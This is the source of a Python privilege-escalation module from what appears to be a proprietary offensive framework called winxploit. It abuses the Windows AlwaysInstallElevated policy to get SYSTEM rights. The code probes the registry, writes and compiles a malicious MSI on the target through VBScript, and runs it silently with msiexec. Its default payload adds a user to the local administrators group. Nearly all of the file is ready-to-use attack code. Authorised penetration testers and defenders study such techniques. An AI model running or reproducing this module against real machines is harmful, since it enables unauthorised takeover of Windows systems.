"""
winxploit.modules.escalation.registry.always_install_elevated - AlwaysInstallElevated Abuse
===========================================================================================

Exploits the ``AlwaysInstallElevated`` Group Policy setting.  When both
the HKLM and HKCU ``AlwaysInstallElevated`` registry values are set to
``1``, any user can install MSI packages with SYSTEM-level privileges.

The module verifies both keys, generates or uploads a malicious MSI, and
executes it via ``msiexec /quiet /qn /i``.

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism: Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import get_reg_dword, sanitize_command_arg

# Payload factory integration: use the WiX XML template for MSI generation.
# Building the actual .msi from the WiX source requires WiX Toolset (candle +
# light) or msitools (wixl) on the attack box.  The VBScript-based MSI
# generator via Windows Installer COM remains the primary on-target approach.
from winxploit.payload.templates.script_templates import generate_msi_payload

# Registry paths for AlwaysInstallElevated
_HKLM_KEY = r"HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer"
_HKLM_WOW64_KEY = r"HKLM\SOFTWARE\WOW6432Node\Policies\Microsoft\Windows\Installer"
_HKCU_KEY = r"HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer"
_VALUE_NAME = "AlwaysInstallElevated"


class AlwaysInstallElevated(BaseModule):
    """Exploit the AlwaysInstallElevated policy to execute an MSI package
    with SYSTEM privileges.

    The attack flow:
    1. Check ``HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer\\AlwaysInstallElevated``
       is set to ``1``.
    2. Check ``HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer\\AlwaysInstallElevated``
       is set to ``1``.
    3. Generate a malicious MSI (or use a user-supplied MSI).
    4. Execute: ``msiexec /quiet /qn /i <msi_path>``.
    5. The MSI installs and its custom actions run as SYSTEM.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/registry/always_install_elevated"
    description = (
        "Exploit AlwaysInstallElevated policy to execute MSI packages "
        "with SYSTEM privileges"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#alwaysinstallelevated",
        "https://docs.microsoft.com/en-us/windows/win32/msi/alwaysinstallelevated",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "MSI installation (EventID 1033/1040 in Application log)",
        "msiexec.exe process creation",
        "MSI file on disk",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _msi_remote_path: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="MSI_PATH",
            description=(
                "Local path to a pre-built MSI payload; if not set, "
                "a simple command-execution MSI will be generated on target"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description=(
                "Command to execute inside the MSI (used when MSI_PATH is empty)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="GENERATE_WIX",
            description=(
                "Also generate WiX XML source via the payload factory and "
                "save it alongside the MSI.  Requires WiX Toolset (candle + "
                "light) or msitools (wixl) to compile into a real .msi.  "
                "The WiX source is saved as an informational artifact; the "
                "on-target VBScript MSI generator remains the primary method."
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: verify both AlwaysInstallElevated keys are set.

        Checks both the native and WOW6432Node registry paths for 32-bit
        compatibility.
        """
        try:
            hklm_enabled = await self._check_registry_value(
                session, _HKLM_KEY, _VALUE_NAME
            )
            # Also check WOW6432Node for 32-bit policy path
            if not hklm_enabled:
                hklm_enabled = await self._check_registry_value(
                    session, _HKLM_WOW64_KEY, _VALUE_NAME
                )
            hkcu_enabled = await self._check_registry_value(
                session, _HKCU_KEY, _VALUE_NAME
            )

            if hklm_enabled and hkcu_enabled:
                return CheckResult.likely_vulnerable(
                    confidence=1.0,
                    details=(
                        "Both HKLM and HKCU AlwaysInstallElevated keys are "
                        "set to 1; MSI packages will install with SYSTEM privileges"
                    ),
                )

            details_parts: list[str] = []
            if not hklm_enabled:
                details_parts.append("HKLM key is NOT set to 1")
            if not hkcu_enabled:
                details_parts.append("HKCU key is NOT set to 1")

            return CheckResult.not_vulnerable(
                details=(
                    f"AlwaysInstallElevated is not fully enabled: "
                    f"{'; '.join(details_parts)}"
                )
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the AlwaysInstallElevated exploit."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            msi_path = self.get_option("MSI_PATH")
            command = self.get_option("COMMAND")

            # Sanitize user-supplied command to prevent injection
            if command:
                try:
                    command = sanitize_command_arg(command)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid COMMAND value: {exc}",
                        output="\n".join(output_lines),
                    )

            # -- Verify the policy is enabled -----------------------------------
            output_lines.append("[*] Checking AlwaysInstallElevated policy...")

            hklm_enabled = await self._check_registry_value(
                session, _HKLM_KEY, _VALUE_NAME
            )
            # Also check WOW6432Node for 32-bit policy path
            if not hklm_enabled:
                hklm_enabled = await self._check_registry_value(
                    session, _HKLM_WOW64_KEY, _VALUE_NAME
                )
            hkcu_enabled = await self._check_registry_value(
                session, _HKCU_KEY, _VALUE_NAME
            )

            output_lines.append(
                f"[*] HKLM AlwaysInstallElevated: "
                f"{'ENABLED' if hklm_enabled else 'DISABLED'}"
            )
            output_lines.append(
                f"[*] HKCU AlwaysInstallElevated: "
                f"{'ENABLED' if hkcu_enabled else 'DISABLED'}"
            )

            if not (hklm_enabled and hkcu_enabled):
                return ModuleResult.failure(
                    error=(
                        "AlwaysInstallElevated is not fully enabled; "
                        "both HKLM and HKCU keys must be set to 1"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Policy is fully enabled")

            # -- Deploy MSI -----------------------------------------------------
            generate_wix = self.get_option("GENERATE_WIX")

            if msi_path:
                # Upload user-supplied MSI
                remote_msi = "C:\\Windows\\Temp\\winxploit_payload.msi"
                output_lines.append(f"[*] Uploading MSI from: {msi_path}")
                upload_success = await session.upload(msi_path, remote_msi)
                if not upload_success:
                    return ModuleResult.failure(
                        error="Failed to upload MSI payload",
                        output="\n".join(output_lines),
                    )
                output_lines.append(f"[+] MSI uploaded to: {remote_msi}")
            else:
                # Generate a simple MSI on target using a command wrapper
                remote_msi = "C:\\Windows\\Temp\\winxploit_payload.msi"
                output_lines.append(
                    "[*] Generating command-execution MSI on target..."
                )
                generated = await self._generate_msi_on_target(
                    session, command, remote_msi
                )
                if not generated:
                    return ModuleResult.failure(
                        error=(
                            "Failed to generate MSI on target; "
                            "consider supplying a pre-built MSI via MSI_PATH"
                        ),
                        output="\n".join(output_lines),
                    )
                output_lines.append(f"[+] MSI generated at: {remote_msi}")

            # Optionally generate and save WiX XML source via the payload
            # factory.  This is an informational artifact that can be compiled
            # into a more robust .msi using WiX Toolset or msitools.
            if generate_wix and command:
                wix_source = generate_msi_payload(command)
                wix_remote = "C:\\Windows\\Temp\\winxploit_payload.wxs"
                output_lines.append(
                    "[*] Generating WiX XML source via payload factory ..."
                )
                # Write WiX source to target for reference
                safe_wix = wix_source.replace("'", "''")
                ps_wix = (
                    f"Set-Content -Path '{wix_remote}' "
                    f"-Value '{safe_wix}' -Force"
                )
                await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "{ps_wix}"',
                )
                output_lines.append(
                    f"[+] WiX XML source saved: {wix_remote}"
                )
                output_lines.append(
                    "[*] To compile: candle payload.wxs && light payload.wixobj -o payload.msi"
                )
                output_lines.append(
                    "[*] Or with msitools: wixl -o payload.msi payload.wxs"
                )
                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=wix_remote,
                        action=ArtifactAction.CREATED,
                        cleanup_command=f'del /f "{wix_remote}"',
                        description="WiX XML source for MSI payload (informational)",
                    )
                )

            self._msi_remote_path = remote_msi
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=remote_msi,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{remote_msi}"',
                    description="Malicious MSI payload for AlwaysInstallElevated",
                )
            )

            # -- Execute MSI ----------------------------------------------------
            output_lines.append(f"[*] Installing MSI: {remote_msi}")
            install_cmd = f'msiexec /quiet /qn /i "{remote_msi}"'
            result = await self._exec(session, install_cmd)

            if result[2] != 0:
                # msiexec may return non-zero for various reasons including
                # the payload executing and the MSI "failing" to install properly
                output_lines.append(
                    f"[!] msiexec returned code {result[2]} "
                    "(may still indicate successful payload execution)"
                )
                if result[0].strip():
                    output_lines.append(f"    stdout: {result[0].strip()}")
                if result[1].strip():
                    output_lines.append(f"    stderr: {result[1].strip()}")
            else:
                output_lines.append("[+] MSI installed successfully")

            output_lines.append(
                "[+] Payload should have executed with SYSTEM privileges"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AlwaysInstallElevated exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "hklm_enabled": True,
                "hkcu_enabled": True,
                "msi_path": self._msi_remote_path,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the deployed MSI file from the target."""
        if not self._msi_remote_path:
            return False

        try:
            result = await self._exec(
                session, f'del /f "{self._msi_remote_path}"'
            )
            return result[2] == 0
        except Exception:
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_registry_value(
        self, session: Any, key_path: str, value_name: str
    ) -> bool:
        """Check if a registry DWORD value is set to ``1``.

        Uses the locale-aware ``get_reg_dword`` helper to parse the
        ``reg query`` output correctly across non-English Windows.

        Args:
            session: The active session.
            key_path: Full registry key path (e.g. ``HKLM\\...``).
            value_name: The value name to check.

        Returns:
            ``True`` if the value exists and equals ``1``.
        """
        cmd = f'reg query "{key_path}" /v {value_name}'
        stdout, _, rc = await self._exec(session, cmd)
        if rc != 0 or not stdout:
            return False

        dword_val = get_reg_dword(stdout, value_name)
        return dword_val == 1

    async def _generate_msi_on_target(
        self, session: Any, command: str, output_path: str
    ) -> bool:
        """Generate a minimal MSI package on the target that executes a command.

        Uses a VBScript-based approach to create an MSI via the Windows
        Installer COM object, which is available on all Windows systems.

        Args:
            session: The active session.
            command: The command to execute.
            output_path: Remote path for the generated MSI.

        Returns:
            ``True`` if the MSI was created successfully.
        """
        # VBScript to create a minimal MSI with a custom action
        vbs_path = "C:\\Windows\\Temp\\winxploit_msi_gen.vbs"
        vbs_content = self._build_msi_generator_vbs(command, output_path)

        # Write the VBS script to target
        # Split into lines and write using echo/redirect
        vbs_lines = vbs_content.split("\n")

        # Write first line (overwrite)
        first_line = vbs_lines[0].replace('"', '""')
        write_result = await self._exec(
            session, f'cmd.exe /c "echo {first_line}> "{vbs_path}""'
        )
        if write_result[2] != 0:
            return False

        # Append remaining lines
        for vbs_line in vbs_lines[1:]:
            escaped_line = vbs_line.replace('"', '""')
            if escaped_line.strip():
                await self._exec(
                    session,
                    f'cmd.exe /c "echo {escaped_line}>> "{vbs_path}""'
                )

        # Execute the VBScript
        exec_result = await self._exec(
            session, f'cscript //nologo "{vbs_path}"'
        )

        # Clean up the VBScript
        await self._exec(session, f'del /f "{vbs_path}"')

        if exec_result[2] != 0:
            return False

        # Verify the MSI was created
        check_result = await self._exec(
            session, f'if exist "{output_path}" echo FOUND'
        )
        return "FOUND" in check_result[0]

    @staticmethod
    def _build_msi_generator_vbs(command: str, output_path: str) -> str:
        """Build VBScript content that creates a minimal MSI package.

        The MSI contains a custom action that executes the specified command
        during installation.
        """
        # Escape single quotes for VBScript
        safe_command = command.replace("'", "''").replace('"', '""')
        safe_path = output_path.replace("'", "''").replace("\\", "\\\\")

        return f"""Dim installer, database, view, record
Set installer = CreateObject("WindowsInstaller.Installer")
Set database = installer.OpenDatabase("{safe_path}", 3)
database.OpenView("CREATE TABLE `Property` (`Property` CHAR(72) NOT NULL, `Value` CHAR(0) NOT NULL PRIMARY KEY `Property`)").Execute Nothing
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES ('ProductCode', '{{00000000-0000-0000-0000-000000000001}}')")
view.Execute Nothing
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES ('ProductVersion', '1.0.0')")
view.Execute Nothing
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES ('Manufacturer', 'Test')")
view.Execute Nothing
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES ('ProductName', 'Test')")
view.Execute Nothing
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES ('ProductLanguage', '1033')")
view.Execute Nothing
database.OpenView("CREATE TABLE `CustomAction` (`Action` CHAR(72) NOT NULL, `Type` INT NOT NULL, `Source` CHAR(72), `Target` CHAR(255) PRIMARY KEY `Action`)").Execute Nothing
Set view = database.OpenView("INSERT INTO `CustomAction` (`Action`, `Type`, `Source`, `Target`) VALUES ('RunCmd', 34, '', '{safe_command}')")
view.Execute Nothing
database.OpenView("CREATE TABLE `InstallExecuteSequence` (`Action` CHAR(72) NOT NULL, `Condition` CHAR(255), `Sequence` INT PRIMARY KEY `Action`)").Execute Nothing
Set view = database.OpenView("INSERT INTO `InstallExecuteSequence` (`Action`, `Sequence`) VALUES ('RunCmd', 1)")
view.Execute Nothing
database.Commit
Set database = Nothing
Set installer = Nothing"""
